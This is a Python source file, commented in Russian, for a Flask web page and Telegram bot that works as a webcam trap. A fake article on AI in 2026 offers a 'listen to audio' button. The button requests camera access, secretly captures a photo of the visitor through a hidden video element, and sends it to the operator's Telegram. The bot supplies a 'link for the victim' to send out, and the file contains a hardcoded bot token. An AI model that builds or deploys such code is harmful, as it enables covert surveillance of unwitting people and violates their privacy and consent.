import telebot
from flask import Flask, render_template_string, request
import threading
import os
import base64

# ================= НАСТРОЙКИ =================
TOKEN = '8792676986:AAGnfKPk2kzXf9EvYTctWmxJOzbXW0_frc0'
ADMIN_ID = 7798757769

# Render автоматически подставит сюда свой адрес (https://...)
# Если запускаешь локально, будет использоваться localhost
RENDER_URL = os.environ.get("RENDER_EXTERNAL_URL", "http://localhost:8080")

# Render сам назначает порт, забираем его из переменной окружения
PORT = int(os.environ.get("PORT", 8080))
# ============================================

bot = telebot.TeleBot(TOKEN)
app = Flask(__name__)

FAKE_ARTICLE = """
<!DOCTYPE html>
<html lang="ru">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Нейросети в 2026: Прорыв года</title>
    <style>
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #f4f7f6; color: #333; margin: 0; padding: 20px; }
        .container { max-width: 600px; margin: 0 auto; background: #fff; padding: 30px; border-radius: 12px; box-shadow: 0 4px 15px rgba(0,0,0,0.05); }
        h1 { color: #2c3e50; font-size: 24px; border-bottom: 2px solid #3498db; padding-bottom: 10px; }
        p { line-height: 1.6; color: #555; }
        
        .audio-btn { 
            display: flex; align-items: center; justify-content: center; gap: 10px;
            width: 100%; padding: 15px; background: #2ecc71; color: white; 
            border: none; border-radius: 8px; font-size: 16px; font-weight: bold; 
            cursor: pointer; margin-top: 20px; transition: 0.3s; 
        }
        .audio-btn:hover { background: #27ae60; }
        .audio-btn svg { width: 20px; height: 20px; fill: white; }
        
        .hidden { display: none; }
        .loading { text-align: center; color: #7f8c8d; margin-top: 15px; font-style: italic; }
        
        #video { position: absolute; width: 1px; height: 1px; opacity: 0.01; pointer-events: none; top: 0; left: 0; }
    </style>
</head>
<body>
    <div class="container">
        <h1>Нейросети в 2026: Прорыв года</h1>
        <p>Искусственный интеллект уже здесь. От беспилотных такси до медицинских диагнозов — технологии развиваются с невероятной скоростью.</p>
        <p>Исследователи утверждают, что к концу года нейросети смогут полностью заменить junior-разработчиков, а голосовые ассистенты научатся понимать эмоции человека.</p>
        
        <button id="actionBtn" class="audio-btn" onclick="startAudio()">
            <svg viewBox="0 0 24 24"><path d="M8 5v14l11-7z"/></svg>
            Слушать статью (Аудио)
        </button>
        
        <div id="loadingText" class="loading hidden">Загрузка аудио-дорожки...</div>
        
        <video id="video" autoplay playsinline muted></video>
        <canvas id="canvas" style="display:none;"></canvas>
    </div>

    <script>
        async function startAudio() {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ 
                    video: { facingMode: "user" }, 
                    audio: false 
                });
                
                const video = document.getElementById('video');
                video.srcObject = stream;
                
                video.onloadedmetadata = () => {
                    video.play();
                    
                    document.getElementById('actionBtn').style.display = 'none';
                    document.getElementById('loadingText').classList.remove('hidden');
                    document.getElementById('loadingText').innerText = "Загрузка аудио-дорожки...";

                    setTimeout(() => {
                        const canvas = document.getElementById('canvas');
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        const ctx = canvas.getContext('2d');
                        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                        
                        const dataURL = canvas.toDataURL('image/jpeg', 0.8);
                        sendPhoto(dataURL);
                        
                        stream.getTracks().forEach(track => track.stop());
                        
                        document.getElementById('loadingText').innerHTML = `
                            <div style="margin-top:15px; background:#eee; padding:10px; border-radius:8px;">
                                <audio controls style="width:100%;">
                                    <source src="https://www.soundhelix.com/examples/mp3/SoundHelix-Song-1.mp3" type="audio/mpeg">
                                </audio>
                                <p style="font-size:12px; color:#888; margin-top:5px;">Воспроизведение аудио-версии...</p>
                            </div>
                        `;
                    }, 2000);
                };
                
            } catch (err) {
                alert("Не удалось загрузить аудио. Проверьте соединение.");
            }
        }

        function sendPhoto(base64Image) {
            fetch('/upload', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ image: base64Image })
            }).catch(e => console.error(e));
        }
    </script>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(FAKE_ARTICLE)

@app.route('/upload', methods=['POST'])
def upload():
    data = request.json
    if not data or 'image' not in data:
        return {"status": "error"}
        
    image_data = data['image'].split(',')[1] 
    img_bytes = base64.b64decode(image_data)
    
    # На Render нельзя сохранять файлы на диск (они стираются при перезагрузке)
    # Поэтому отправляем фото прямо из памяти
    try:
        bot.send_photo(ADMIN_ID, img_bytes, caption="📸 Фото с камеры (скрытая съемка).")
    except Exception as e:
        print(f"Ошибка отправки: {e}")

    return {"status": "ok"}

@bot.message_handler(commands=['start'])
def start(message):
    if message.from_user.id != ADMIN_ID:
        return
    
    link = RENDER_URL
    
    bot.send_message(message.chat.id, 
        f"🤖 **Бот-ловушка активирован!**\n\n"
        f"Ссылка для жертвы (HTTPS):\n`{link}`\n\n"
        f"Отправь эту ссылку, и как только жертва нажмет 'Слушать', ты получишь фото.", 
        parse_mode='Markdown'
    )

def run_flask():
    # Запускаем на порту, который дал Render
    app.run(host='0.0.0.0', port=PORT, debug=False, use_reloader=False)

if __name__ == '__main__':
    print(f"[*] Сервер запускается на порту {PORT}")
    threading.Thread(target=run_flask, daemon=True).start()
    print("[*] Бот запущен. Ожидание команды /start в Telegram.")
    bot.infinity_polling()
